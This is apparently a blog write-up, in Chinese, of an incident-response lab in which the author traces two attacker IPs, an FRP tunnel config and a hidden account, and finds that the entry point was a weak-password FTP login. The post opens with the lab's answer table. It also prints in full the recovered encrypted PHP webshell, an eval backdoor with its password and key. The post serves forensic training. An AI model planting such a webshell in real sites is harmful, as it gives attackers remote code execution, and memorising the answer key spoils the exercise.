+++
date = '2026-12-12T22:34:29+08:00'
draft = false
title = '应急响应-知攻善防web2'
+++

好的解题文章：https://developer.cloud.tencent.com/article/2457845

## 过关要求

| 攻击者 IP 1、IP 2 | `192.168.126.135`、`192.168.126.129` |
| ----------------- | ------------------------------------ |
| WebShell 文件名   | `system.php`                         |
| WebShell 密码     | `hack6618`                           |
| QQ 号             | `777888999321`                       |
| 伪服务器 IP       | `256.256.66.88`                      |
| 服务器端口        | `65536`                              |
| 入侵方式选择题    | **FTP**                              |
| 隐藏用户名        | `hack887$`                           |

## 攻击者的ip地址（2个）

按照密码administrator / Zgsf@qq.com 去登录账户

**第一个攻击者ip**

进来看到小皮，查看中间件日志

nginx的日志全被删掉了，只有apache日志还在

![image-20261212214315229](image-20261212214315229.png)

这种格式就是ipv6的回环地址，

再有的下面就是全部是192.168.126.135  显然这个就是攻击者的ip地址

看到日志显示，最后访问的都是system.php这个文件，第一感觉就是web服务被打穿了，攻击者任意文件上传了

果然是webshell，查了这个webshell是属于 **冰蝎 (Behinder)** 或类似加密型 webshell 的变体  

```php
<?php
@session_start();
@set_time_limit(0);
@error_reporting(0);
function encode($D,$K){
    for($i=0;$i<strlen($D);$i++) {
        $c = $K[$i+1&15];
        $D[$i] = $D[$i]^$c;
    }
    return $D;
}
$pass='hack6618';
$payloadName='payload';
$key='7813d1590d28a7dd';
if (isset($_POST[$pass])){
    $data=encode(base64_decode($_POST[$pass]),$key);
    if (isset($_SESSION[$payloadName])){
        $payload=encode($_SESSION[$payloadName],$key);
        if (strpos($payload,"getBasicsInfo")===false){
            $payload=encode($payload,$key);
        }
		eval($payload);
        echo substr(md5($pass.$key),0,16);
        echo base64_encode(encode(@run($data),$key));
        echo substr(md5($pass.$key),16);
    }else{
        if (strpos($data,"getBasicsInfo")!==false){
            $_SESSION[$payloadName]=encode($data,$key);
        }
    }
}
```

**第二个攻击者ip**

去查看windows日志去获取相关信息，

使用命令`compmgmt.msc`打开计算机管理，在`系统工具->事件查看器->Windows日志->安全`中，点击`筛选当前日志`，筛选事件ID是4624的登录成功日志，发现192.168.126.129曾经登录过。再筛选4625 查看登录失败日志，无法证明是爆破的

![image-20261212221120650](image-20261212221120650.png)

不知道为啥我这里看不到源网络ip地址，

**筛选事件id 4720创建账号日志**

看到创建账户的时间刚好在  2024/4/29 大量登录日志那里 应该是攻击者创建了系统用户

![image-20261212221658455](image-20261212221658455.png)

## 攻击者的webshell名字

system.php

## 攻击者的伪造qq号

在windows文件发现frp文件

![image-20261212221940997](image-20261212221940997.png)

直接是在qq目录下，frp内网穿透文件是通过qq传输的，所以攻击者的qq号是777888999321

## 攻击者的伪服务器ip地址

![image-20261212222311712](image-20261212222311712.png)

通过frpc.ini的配置文件内容看到攻击者的服务器ip地址。

到此后面的攻击者创建的隐藏用户名，攻击者服务器的攻击端口，都已经排查到了

## 攻击者的攻击手段

这一部分，讲解的很详细，见参考文章第六部分

https://developer.cloud.tencent.com/article/2457845

攻击者居然不是web服务打穿的，而是ftp文件共享服务来进行的webshell上传

查看ftp日志：
![image-20261212223025397](image-20261212223025397.png)

查看应该是弱口令爆破登录上了admin账户，

![image-20261212223114247](image-20261212223114247.png)

然后成功上传了webshell上去



